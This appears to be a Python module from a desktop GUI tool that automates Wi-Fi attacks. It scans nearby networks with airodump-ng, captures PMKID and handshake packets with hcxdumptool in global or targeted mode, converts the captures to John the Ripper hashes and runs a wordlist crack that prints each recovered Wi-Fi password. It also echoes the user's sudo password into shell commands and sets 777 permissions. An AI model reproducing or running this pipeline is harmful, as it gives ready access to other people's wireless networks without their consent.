__all__ = [
    'EnvironmentCheckJob',
    'ScanWifiJob',
    'UbuntuGlobalPacketCaptureJob',
    'UbuntuFilterPacketCaptureJob',
    'UbuntuWebCheckJob',
    'UbuntuPmkidDownloadJob',
    'UbuntuPmkidInstallJob',
    'UPCContext'
]

import copy
import fcntl
import os
import io
import json
import pathlib
import re
import struct
import time
import select
import subprocess
import pexpect

from mlib.file_tool import unique_filename, scan_directory
from mlib.ps_tool import ps_kill
from mlib.shell_exec import ShellExec
from mlib.web_tool import WebTool
from mlib.hccapx2john import hccapx2john

from utils import Utils
from modules.ui_manager.network_manager.packet_capture.public.core import (AbstractEnvironmentCheckJob,
                                                                           AbstractScanWifiJob,
                                                                           AbstractInterfaceUpdateWork,
                                                                           AbstractWebCheckJob,
                                                                           AbstractCrackPackWork)
from modules.ui_manager.network_manager.packet_capture.public.pcap_utils import wifi_info_by_csv
from modules.ui_manager.network_manager.packet_capture.public.pc_message import PCMessage
from modules.ui_manager.network_manager.packet_capture.core.pmkid_base import AbstractPmkidPacketCaptureJob, AbstractPmkidDownloadJob, AbstractPmkidInstallJob, \
    AbstractCrackPackJob
from modules.ui_manager.network_manager.packet_capture.joblib.error import check_packages
from modules.ui_manager.network_manager.packet_capture.joblib.context import PCContext, ReportType
from modules.ui_manager.network_manager.packet_capture.joblib.timer import TimerThread
from modules.ui_manager.network_manager.packet_capture.joblib.control import PCControlCodes
from modules.ui_manager.network_manager.packet_capture.error_ubuntu import (packet_capture_environmental_check,
                                                                            PCErrorCodes, check_pmkid_package,
                                                                            check_pmkid_install)
from modules.ui_manager.network_manager.packet_capture.public.work_dir import WorkDirFactory

from PySide6.QtCore import QTimer
from PySide6.QtCore import Signal

default_package_mint = "更新包"
default_package_win32 = "Windows更新包"


class UPCContext(PCContext):
    @property
    def interface(self):
        """网卡设备"""
        return self.config.get_prop('pmkid.mint.interface')

    @interface.setter
    def interface(self, value):
        self.config.set_prop('pmkid.mint.interface', value)

    @property
    def scan_time(self):
        """扫描时间"""
        return self.config.get_prop('pmkid.mint.scan_time')

    @scan_time.setter
    def scan_time(self, value):
        self.config.set_prop('pmkid.mint.scan_time', value)

    @property
    def local_work_dir(self):
        return self.config.get_prop('pmkid.mint.work_dir')

    @local_work_dir.setter
    def local_work_dir(self, value):
        self.config.set_prop('pmkid.mint.work_dir', value)

    @property
    def remote_work_dir(self):
        return self.config.get_prop('pmkid.mint.work_dir')

    @remote_work_dir.setter
    def remote_work_dir(self, value):
        self.config.set_prop('pmkid.mint.work_dir', value)

    @property
    def save_dir(self):
        return self.config.get_prop('pmkid.mint.save_dir')

    @save_dir.setter
    def save_dir(self, value):
        self.config.set_prop('pmkid.mint.save_dir', value)

    @property
    def interval(self):
        """界面刷新间隔时间"""
        return self.config.get_prop('pmkid.mint.interval')

    @interval.setter
    def interval(self, value):
        self.config.set_prop('pmkid.mint.interval', value)

    @property
    def auto_finish(self):
        """自动结束时间"""
        return self.config.get_prop('pmkid.mint.auto_finish')

    @auto_finish.setter
    def auto_finish(self, value):
        self.config.set_prop('pmkid.mint.auto_finish', value)

    @property
    def auto_open_dir(self):
        """自动结束时间"""
        return self.config.get_prop('pmkid.mint.auto_open_dir')

    @auto_open_dir.setter
    def auto_open_dir(self, value):
        self.config.set_prop('pmkid.mint.auto_open_dir', value)

    @property
    def page_index(self):
        """当前视图索引"""
        return self.config.get_prop('pmkid.mint.page_index')

    @page_index.setter
    def page_index(self, value):
        self.config.set_prop('pmkid.mint.page_index', value)

    @property
    def install_package_dir(self):
        """当前视图索引"""
        return self.config.get_prop('pmkid.mint.install_package_dir')

    @install_package_dir.setter
    def install_package_dir(self, value):
        self.config.set_prop('pmkid.mint.install_package_dir', value)

    def create_work_dir(self):
        self._mk_work_dir()
        self.clean_temp()
        # if not os.path.exists(self.work_dir):
        #     os.makedirs(self.work_dir, exist_ok=True)

    def clean_temp(self):
        if self.work_dir:
            self.work_dir.destroy_files()

    def _mk_work_dir(self):
        """
        创建抓包临时工作目录
        :param work_dir:
        :return:
        """
        # 创建抓包临时工作目录
        factory = WorkDirFactory()
        self.work_dir = factory.create(self.local_work_dir,
                                       self.remote_work_dir,
                                       None,
                                       self.fs_type,
                                       use_subdir=True)


def get_default_path(sys='Mint'):
    """
    获取默认路径
    :param sys: Mint, Windows
    :return: 默认路径
    """
    desktop = Utils.get_desktop_path()
    default_package = (default_package_mint
                       if sys == 'Mint' else default_package_win32)
    return os.path.join(desktop, f"{default_package}-{time.strftime('%m%d')}")


def save_file(filename, data):
    path = get_default_path("Mint")
    os.makedirs(path, exist_ok=True)
    with open(os.path.join(path, filename), 'w') as file:
        file.write(data)


def save_json(filename, data, sort_keys=False, indent=None):
    path = get_default_path("Mint")
    os.makedirs(path, exist_ok=True)
    filepath = os.path.join(path, filename)
    with open(filepath, "w", encoding="utf8") as f:
        json.dump(data, f, ensure_ascii=False, sort_keys=sort_keys, indent=indent)


class EnvironmentCheckJob(AbstractEnvironmentCheckJob):
    name = "EnvironmentCheckJob"

    def job(self):
        context = self.context
        context.info('开始检测运行环境')

        error_codes = packet_capture_environmental_check(context)
        if error_codes:
            context.control(PCControlCodes.StopAllJob)
            context.send_message(error_codes, PCMessage.ErrorCodes)

            while True:
                if self.status != self.JobStatus.Running:
                    break
                time.sleep(0.1)

        context.success('运行环境检测完成')


class ScanWifiJob(AbstractScanWifiJob):
    name = 'ScanWifiJob'

    def clean_temp(self):
        context = self.context
        work_dir = context.work_dir.local_dir
        ShellExec.sudo_exec(f"rm -f {work_dir}/*.csv")

    def job(self):
        # # breakpoint()

        # 创建工作目录
        context = self.context
        context.create_work_dir()
        self.clean_temp()
        context.text('开始扫描wifi信号')

        # 准备数据与变量
        interface = context.interface
        scan_time = context.scan_time

        scan_name = unique_filename(context.work_dir.local_dir, 'scan')

        # 启动 airodump-ng 扫描进程 开始扫描wifi信号
        cmd = f"airodump-ng {interface} -w {scan_name} -o csv --background 1"
        proc = ShellExec.sudo_popen(cmd)

        # 等待用户设置的时间，扫描信号
        self.context.text('扫描结束剩余时间：')
        start_time = time.time()
        while (time.time() - start_time) < scan_time:
            ts = str(max(int(scan_time - (time.time() - start_time)), 0))
            self.context.text(f'{ts}秒')
            self.sync_wifi_table()
            if self.status != self.JobStatus.Running:
                break
            time.sleep(1)

        # 结束 airodump-ng 扫描进程
        ps_kill(proc.pid, Utils.password)

        if proc.poll() is None:
            try:
                proc.kill()
            except Exception:
                pass

        # 扫描检测到的信号信息储存文件
        wifi_table = self.sync_wifi_table()
        wifi_table = self.examine_dir_hccapx(wifi_table)
        if not wifi_table and self.status == self.JobStatus.Running:
            error_codes = [PCErrorCodes.PublicScanFailed]
            context.control(PCControlCodes.StopAllJob)
            context.send_message(error_codes, PCMessage.ErrorCodes)

        context.success('扫描wifi信号完成')

    def examine_dir_hccapx(self, wifi_table: dict):
        for file_hccapx in os.listdir(self.context.save_dir):
            if not file_hccapx.endswith(".hccapx"):
                continue
            mac = self.get_hccapx_mac(self.context.save_dir + os.sep + file_hccapx).upper()

            if wifi_table.get(mac):
                if wifi_table[mac]["essid"] == file_hccapx[:-7]:
                    wifi_table[mac]["captured"] = True
        return wifi_table

    def get_hccapx_mac(self, hccapx_file_path):

        with open(hccapx_file_path, "rb") as f:
            while True:
                chunk = f.read(393)
                if len(chunk) < 393:
                    break
                (
                    signature, version, msg_pair, essid_len,
                    essid, keyver, keymic, mac_ap, nonce_ap,
                    mac_sta, nonce_sta, eapol_len, eapol
                ) = struct.unpack("<IIBB32sB16s6s32s6s32sH256s", chunk)
        return ":".join(f"{b:02x}" for b in mac_ap)

    def sync_wifi_table(self):
        """
        扫描检测到的信号信息储存文件,检索wifi信息并刷新界面显示
        :return:
        """
        context = self.context
        wifi_table = {}
        files = scan_directory(context.work_dir.local_dir, file_types=('.csv',))
        for filepath in files:
            if filepath.endswith('.csv'):
                wifi_table = wifi_info_by_csv(filepath)
                break

            shell_pass = Utils.password.replace("'", "'\"'\"'")  # 在bash中单引号中不能再有单引号，但可以用这种包裹的方法
            os.system("echo '%s' | sudo -S rm '%s'" % (shell_pass, filepath))

        context.wifi_table.clear()
        context.wifi_table.update(wifi_table)
        msg = dict(
            type=PCMessage.CreateTreeItems,
            data=wifi_table
        )
        self.context.send_message(msg, PCMessage.UpdateInterface)
        return wifi_table


class InterfaceUpdateWork(AbstractInterfaceUpdateWork):
    def work(self, context: PCContext, job, dumpfile):
        self.update_interface(context, job, dumpfile)

        if job.mode == AbstractPmkidPacketCaptureJob.PCMode.Filter:
            uncapture_count = 0
            for wifi in context.wifi_table.values():
                uncapture_count += max(wifi['use'] - wifi['captured'], 0)
            if not uncapture_count:
                context.warning('所有wifi都已经抓获了，结束抓包！')
                context.control(PCControlCodes.StopAllJob)

        if job.process and job.process.poll() == None and job.line_processing_time:
            if time.time() - job.line_processing_time > (context.interval + 30):
                context.error('抓包软件长时间未响应，停止抓包，可能仍然有抓到的包。\n如果要继续抓包，请尝试再次运行抓包！')
                ps_kill(job.process.pid, Utils.password)


class UbuntuPmkidPacketCaptureJob(AbstractPmkidPacketCaptureJob):
    def __init__(self, context: PCContext, parent=None):
        super(UbuntuPmkidPacketCaptureJob, self).__init__(context, parent)
        self.mode = self.PCMode.Global  # 抓包模式
        self.line_processing_time = 0
        self.process = None

    def clean_temp(self):
        context = self.context
        work_dir = context.work_dir.local_dir
        ShellExec.sudo_exec(f"rm -rf {work_dir}/* 2>/dev/null")

    def init(self, job_thread):
        super(UbuntuPmkidPacketCaptureJob, self).init(job_thread)
        self.line_processing_time = 0
        self.process = None

    def job(self):

        # 创建工作目录
        context = self.context
        context.create_work_dir()
        self.clean_temp()
        dumpfile = unique_filename(context.work_dir.local_dir, 'dumpfile', '.pcapng')
        self.temps.append(dumpfile)
        error_number = 0

        context.text('全局抓包开始' if self.mode == self.PCMode.Global else '过滤抓包开始')
        self.ctl_network_service('stop')
        if self.mode == self.PCMode.Global:
            cmd = f"hcxdumptool -i wlan0 -o '{dumpfile}' --active_beacon --enable_status=15"
        else:  # Filter
            ap_mac_file = unique_filename(context.work_dir.local_dir, 'ap_mac_filter')
            self.temps.append(ap_mac_file)
            with open(ap_mac_file, 'w') as file:
                for wifi in context.wifi_table.values():
                    if wifi['use']:
                        file.write(wifi['bssid'].replace(':', ''))
                        file.write('\n')
            cmd = f"hcxdumptool -i wlan0 -o '{dumpfile}' --filtermode=2 --filterlist_ap='{ap_mac_file}' --enable_status=15"
        self.process = ShellExec.sudo_popen(cmd)

        stdout = io.TextIOWrapper(self.process.stdout)
        stderr = io.TextIOWrapper(self.process.stderr)

        self.line_processing_time = time.time()  # 初始化行处理时间
        work = InterfaceUpdateWork(args=(context, self, dumpfile))
        timer_thread = TimerThread(work, context.interval * 1000)
        timer_thread.start()

        # 自动结束数据
        auto_finish = self.AutoFinish()
        auto_finish.prev_time = time.time()
        auto_finish.prev_table = copy.deepcopy(self.context.wifi_table)
        reads = [stdout.fileno(), stderr.fileno()]

        while True:
            self.line_processing_time = time.time()
            # 检查是否满足结束条件
            if context.wifi_table != auto_finish.prev_table:
                auto_finish.prev_time = time.time()
                auto_finish.prev_table = copy.deepcopy(self.context.wifi_table)
                msg = dict(
                    type=PCMessage.ProgressTimeout,
                    data=0
                )
                context.send_message(msg, PCMessage.UpdateInterface)
            else:  # 结束抓包
                msg = dict(
                    type=PCMessage.ProgressTimeout,
                    data=int(time.time() - auto_finish.prev_time)
                )
                context.send_message(msg, PCMessage.UpdateInterface)
                if ((time.time() - auto_finish.prev_time) >= self.context.auto_finish) and self.context.auto_finish:
                    self.context.warning('已超出自动结束时间，结束抓包！')
                    break

            # 如果已经停止或者进程已经退出则停止
            if self.status != self.JobStatus.Running:
                break
            if self.process.poll() != None:  # 抓包进程还在运行中
                break
            try:
                res = select.select(reads, [], [], 1.0)
            except Exception:
                continue
            for fd in res[0]:
                if stdout.fileno() == fd:
                    line = stdout.readline()
                    context.text(line)
                elif stderr.fileno() == fd:
                    line = stderr.readline()
                    context.error(line)
                    error_number += 1

        if self.process and self.process.poll() == None:
            ps_kill(self.process.pid, Utils.password)

        self.ctl_network_service('restart')
        try:
            timer_thread.quit()
            timer_thread.wait(100)
            timer_thread.setTerminationEnabled(True)
            timer_thread.terminate()
        except Exception:
            pass

        # 保存抓包结果
        self.save_hccapx(dumpfile)
        context.text('全局抓包结束' if self.mode == self.PCMode.Global else '过滤抓包结束')

    def ctl_network_service(self, ctl):
        ShellExec.sudo_exec(f"systemctl {ctl} wpa_supplicant.service")
        ShellExec.sudo_exec(f"systemctl {ctl} NetworkManager.service")

    def clean(self):
        """
        任务被停止时调用，用于清理
        :return:
        """
        self.process = None
        for file in self.temps:
            if os.path.exists(file):
                ShellExec.sudo_exec(f"rm -f {file}")
        super().clean()


class UbuntuGlobalPacketCaptureJob(UbuntuPmkidPacketCaptureJob):
    name = 'UbuntuGlobalPacketCaptureJob'

    def __init__(self, context: PCContext, parent=None):
        super(UbuntuGlobalPacketCaptureJob, self).__init__(context, parent)
        self.mode = self.PCMode.Global  # 抓包模式


class UbuntuFilterPacketCaptureJob(UbuntuPmkidPacketCaptureJob):
    name = 'UbuntuFilterPacketCaptureJob'

    def __init__(self, context: PCContext, parent=None):
        super(UbuntuFilterPacketCaptureJob, self).__init__(context, parent)
        self.mode = self.PCMode.Filter  # 抓包模式


class UbuntuWebCheckJob(AbstractWebCheckJob):
    name = 'UbuntuWebCheckJob'

    def job(self):
        context = self.context
        if not self.web_testing_by_foreign():
            error_codes = [PCErrorCodes.PublicNoWeb]
            context.control(PCControlCodes.StopAllJob)
            context.send_message(error_codes, PCMessage.ErrorCodes)

            while True:
                if self.status != self.JobStatus.Running:
                    break
                time.sleep(0.1)

    @classmethod
    def web_testing_by_foreign(cls):
        """
        测试外网连接状态
        :return:
        """
        try:
            html = WebTool.connect("https://www.google.com", use_proxy=True, timeout=30)
            return True
        except Exception as e:
            pass
        return False


class UbuntuPmkidDownloadJob(AbstractPmkidDownloadJob):
    name = 'UbuntuPmkidDownloadJob'

    def job(self):
        context = self.context
        package_dir = context.install_package_dir
        is_finish = True

        if not os.path.exists(package_dir) or not package_dir:
            context.report(ReportType.Warning, '请设置一个有效的安装包储存目录！')
            context.control(PCControlCodes.StopAllJob)
            return

        #  清理下载目录
        ShellExec.sudo_exec(f"rm -f {package_dir}/*.deb")
        ShellExec.sudo_exec(f"rm -f {package_dir}/*.tar.gz")

        # 下载软件包
        links = {
            # 'hcxdumptool': self.get_hcxdumptool_link(),
            # 'hcxtools': self.get_hcxtools_link(),
        }

        for name, link in links.items():
            ok_download = False
            if self.status != self.JobStatus.Running:
                is_finish = False
                break
            if link:
                context.info('正在下载：%s' % name)
                ok_download, exit_code, exist_error = self.aria2c_download(link)
                context.text(f'code: {exit_code}, error: {bool(exist_error)}')
                if ok_download:
                    context.success('下載完成：%s' % name)
                else:
                    context.error('下載失敗：%s' % name)
            is_finish &= ok_download

        packages = []

        if self.status == self.JobStatus.Running:
            # 下载依赖

            ok_download, download_packages, undiscovered_packages = self.apt_download(
                ['pkg-config', 'libcurl4-openssl-dev', 'libssl-dev', 'zlib1g-dev', 'aircrack-ng'],
                package_dir)  # tshark
            packages.extend(download_packages)

            if ok_download:
                context.success('下載完成：pmkid依赖')
            else:
                context.error('下載失敗：pmkid依赖')
            is_finish &= ok_download

        p_dir = os.path.join(Utils.preset_path, 'NetworkManager', 'Pmkid', 'Package')
        ShellExec.sudo_exec(f"cp -f '{os.path.join(p_dir, 'hcxdumptool_6.0.5-2_amd64.deb')}' '{package_dir}'")
        ShellExec.sudo_exec(f"cp -f '{os.path.join(p_dir, 'hcxtools-6.2.5.tar.gz')}' {package_dir}")
        username = ShellExec.exec('whoami')[1].strip('\n\r ')
        ShellExec.sudo_exec(f'chown -R {username} "{package_dir}"')
        ShellExec.sudo_exec(f'chmod -R 777 "{package_dir}"')
        # 检测是否下载完成
        if check_packages(packages, [package_dir]):
            context.report(ReportType.Info, '下载完成')
        else:
            context.report(ReportType.Error, '下载失败')
            context.control(PCControlCodes.StopAllJob)


class UbuntuPmkidInstallJob(AbstractPmkidInstallJob):
    name = 'UbuntuPmkidInstallJob'

    def job(self):
        context = self.context
        package_dir: str = context.install_package_dir.rstrip('/')

        if not os.path.exists(package_dir) or not package_dir:
            context.report(ReportType.Warning, '请设置一个有效的安装包储存目录！')
            context.control(PCControlCodes.StopAllJob)
            return

        # 拷贝pmkid安装包
        p_dir = os.path.join(Utils.preset_path, 'NetworkManager', 'Pmkid', 'Package')
        ShellExec.sudo_exec(f"cp -f '{os.path.join(p_dir, 'hcxdumptool_6.0.5-2_amd64.deb')}' '{package_dir}'")
        ShellExec.sudo_exec(f"cp -f '{os.path.join(p_dir, 'hcxtools-6.2.5.tar.gz')}' {package_dir}")

        if not check_pmkid_package([package_dir]):
            context.report(ReportType.Error, '下载的包存在缺失，请检查补全缺失的包，或尝试手动安装！')
            context.control(PCControlCodes.StopAllJob)
            return

        context.info(f'正在执行:sudo dpkg -i {package_dir}/*.deb')
        ShellExec.sudo_exec(f"dpkg -i {package_dir}/*.deb")

        shell_pass = Utils.password.replace("'", "'\"'\"'")  # 在bash中单引号中不能再有单引号，但可以用这种包裹的方法

        hcxtools_packages = scan_directory(package_dir, file_types=('.gz',))
        if hcxtools_packages:
            hcxtools_package = hcxtools_packages[0]
            hcxtools_name = os.path.basename(hcxtools_package)
            hcxtools_dir = hcxtools_name[:-7]
            code = f"""
cd {package_dir}
echo '{shell_pass}'|sudo -S tar -xvf  {hcxtools_name}
cd {hcxtools_dir}
echo '{shell_pass}' |sudo -S make
echo '{shell_pass}' |sudo -S make install
cd ..
sudo rm -rf ./{hcxtools_dir}
"""
            ShellExec.exec(code)

        if check_pmkid_install(context):
            context.report(ReportType.Info, '安装完成')
        else:
            context.report(ReportType.Error, '安装失败，可能存在缺失的包，请检查补全缺失的包，或尝试手动安装！')
            context.control(PCControlCodes.StopAllJob)


class CrackPackJob(AbstractCrackPackJob):
    name = 'CrackPackJob'

    def job(self):
        self.context.status = self.context.PCStatus.Running
        self.john_file_list = []
        self.process_dict = {}

        context = self.context
        package_dir = context.package_dir

        if not os.path.exists(package_dir) or not package_dir:
            context.report(ReportType.Warning, '请设置一个有效的握手包储存目录！')
            context.control(PCControlCodes.StopAllJob)
            return

        package_path = pathlib.Path(package_dir)
        for file in package_path.glob("*.hccapx"):
            with open(file, 'rb') as fd:
                john_file_path = f"{package_dir}/{file.name}.john"
                with open(john_file_path, "w") as wf:
                    while True:
                        hccapxstruct = fd.read(393)
                        if not hccapxstruct:
                            break

                        john = hccapx2john(hccapxstruct, 8, True, str(file).encode())
                        if john:
                            wf.write(john.decode('utf-8', errors='ignore'))
                            self.john_file_list.append(john_file_path)

        self.context.crack_stop = False

        work = CrackPackWork(args=(context, self))
        self.timer_thread = TimerThread(work, 0)
        self.timer_thread.start()
        self.timer_thread.wait()
        self.context.status = self.context.PCStatus.Stop

    def stop(self):
        super().stop()
        self.context.error("破解已终止！！")
        try:
            self.process.terminate()
        except:
            pass

        self.timer_thread.quit()


class CrackPackWork(AbstractCrackPackWork):

    def work(self, context: PCContext, job):
        context.info("开始破解，请耐心等待……")
        try:
            os.remove(f"{os.getcwd()}/bin/John the Ripper/john.rec")
        except FileNotFoundError:
            pass

        for john_file in job.john_file_list:
            ssid_set = set()
            with open(john_file, "r") as rf:
                data = rf.readline()
                result = re.match("(.+):[$].+#.+:.+:.+:.+::.+:.+:.+", data)
                if result:
                    ssid_set.add(result.groups()[0])

            print(ssid_set)

            cmd = f"'{os.getcwd()}/bin/John the Ripper/john' --wordlist={os.getcwd()}/bin/password.lst {john_file}"

            job.process = pexpect.spawn(cmd)
            process = job.process

            interval = 0.2

            while process.isalive():
                process.sendline(b'\n')

                # 检查标准输出和标准错误流是否有数据
                ready_to_read, _, __ = select.select([process.fileno()], [], [])
                if ready_to_read:
                    btext = process.readline()
                    try:
                        text = btext.decode()
                    except UnicodeDecodeError as u_error:
                        print(btext)
                        print(u_error)
                    finally:
                        if text.strip():
                            print('info:' + text, end="")
                            if "ETA:" in text:
                                interval = 1
                                result = re.match(".+?(\d{1,2})[.]\d{2}%.+", text)
                                job.context.change_crack_progress_signal.emit(int(result.groups()[0]))
                            elif result := re.match(".+[ ]{9}[(]([!-z]+).*[)].*", text):
                                print(text)
                                ssid_set.remove(result.groups()[0])
                                if not ssid_set:
                                    process.sendline(b'q\n')
                                    print("退出程序...")

                            else:
                                job.context.info(text)

                time.sleep(interval)

            job.process.wait()
            job.context.change_crack_progress_signal.emit(100)
            cmd = f"cd '{os.getcwd()}/bin/John the Ripper' && ./john --show {john_file}"
            result = ShellExec.exec(cmd)

            result_list = result[1].split("\n")
            if result_list and result_list[0].startswith("0 password hashes cracked"):
                context.error(f"{john_file[:-5]} 未能成功破解！！")
            elif result_list:
                crack_result_set = set()
                for crack_result in result_list:
                    if "hashes cracked" in crack_result:
                        break
                    crack_result_list = crack_result.split(":")
                    if len(crack_result_list) < 2:
                        continue

                    crack_result_set.add((crack_result_list[0], crack_result_list[1]))

                for crack_result in crack_result_set:
                    context.success(f"{crack_result[0]} 密码是：{crack_result[1]}")

            job.john_file_list.remove(john_file)

        else:
            context.control(PCControlCodes.StopAllJob)
            job.timer_thread.quit()
